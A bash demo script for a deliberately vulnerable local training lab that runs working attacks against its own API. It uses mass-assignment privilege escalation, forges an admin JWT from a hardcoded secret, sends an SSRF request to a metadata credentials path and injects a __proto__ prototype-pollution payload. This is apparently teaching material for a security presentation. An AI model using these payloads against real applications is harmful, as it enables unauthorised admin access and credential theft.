#!/usr/bin/env bash
# Demo script: walks through all five findings against the running lab.
# Run `npm run init`, then `npm start` and `npm run metadata` in two other
# terminals, THEN run this. Everything here is also narrated in the
# slide deck, in this order.

set -uo pipefail
BASE="https://127.0.0.1:3443"
PASS_LINE=$(grep "^alice " evidence/setup.log 2>/dev/null)

pause() { read -rp "   [press enter to continue] " _; }
section() { echo; echo "=================================================="; echo "$1"; echo "=================================================="; }

if [ -z "${ALICE_PASSWORD:-}" ]; then
    echo "Set ALICE_PASSWORD to the plaintext password 'npm run init' printed for alice,"
    echo "e.g.:  ALICE_PASSWORD=xxxx ./demo.sh"
    exit 1
fi

section "Baseline: alice logs in and can only see her own record"
ALICE_TOKEN=$(curl -sk -X POST "$BASE/api/login" -H "Content-Type: application/json" \
    -d "{\"username\":\"alice\",\"password\":\"$ALICE_PASSWORD\"}" | node -pe 'JSON.parse(require("fs").readFileSync(0)).token')
echo "token: ${ALICE_TOKEN:0:24}..."
curl -sk "$BASE/api/employees/1" -H "Authorization: Bearer $ALICE_TOKEN"; echo
echo "-- trying bob's record (id 2) --"
curl -sk "$BASE/api/employees/2" -H "Authorization: Bearer $ALICE_TOKEN"; echo
pause

section "VULN 1 (CWE-532): plaintext credentials in logs"
echo "Re-run 'npm run init' and pipe it: npm run init > evidence/setup.log"
echo "Then: grep alice evidence/setup.log   <-- plaintext password, right there."
pause

section "VULN 2 (CWE-915): mass assignment -> privilege escalation"
echo "-- alice PATCHes her own profile, sneaking role:admin into the body --"
curl -sk -X PATCH "$BASE/api/profile" -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" -d '{"department":"Finance","role":"admin"}'; echo
echo "-- she logs in again to pick up a token with her new role --"
ALICE_TOKEN=$(curl -sk -X POST "$BASE/api/login" -H "Content-Type: application/json" \
    -d "{\"username\":\"alice\",\"password\":\"$ALICE_PASSWORD\"}" | node -pe 'JSON.parse(require("fs").readFileSync(0)).token')
echo "-- now she can read EVERYONE, including the real admin account --"
curl -sk "$BASE/api/employees/2" -H "Authorization: Bearer $ALICE_TOKEN"; echo
curl -sk "$BASE/api/employees/5" -H "Authorization: Bearer $ALICE_TOKEN"; echo
pause

section "VULN 3 (CWE-798): hardcoded JWT secret -> forge an admin token, no password needed"
FORGED=$(node -e '
const jwt = require("jsonwebtoken");
console.log(jwt.sign({ id: 999, username: "mallory", role: "admin" }, "alains-lab-super-secret-2024", { expiresIn: "1h" }));
')
echo "forged token (never called /api/login): ${FORGED:0:24}..."
curl -sk "$BASE/api/employees/5" -H "Authorization: Bearer $FORGED"; echo
pause

section "VULN 4 (CWE-918): SSRF -- avatar import reaches an internal-only service"
echo "(requires: npm run metadata  running in another terminal)"
curl -sk -X POST "$BASE/api/avatar/import" -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" \
    -d '{"url":"http://127.0.0.1:7777/latest/meta-data/iam/security-credentials/admin"}'; echo
pause

section "VULN 5 (CWE-1321): prototype pollution"
echo "-- before: a totally unrelated object/route is not admin --"
curl -sk "$BASE/api/settings/whoami-unrelated"; echo
echo "-- pollute Object.prototype via the settings merge --"
curl -sk -X PATCH "$BASE/api/settings" -H "Authorization: Bearer $ALICE_TOKEN" \
    -H "Content-Type: application/json" -d '{"__proto__":{"isAdmin":true}}'; echo
echo "-- after: the SAME unrelated object/route now reports isAdmin true, process-wide --"
curl -sk "$BASE/api/settings/whoami-unrelated"; echo

section "Done. Restart the server (and re-run npm run init) to reset state."
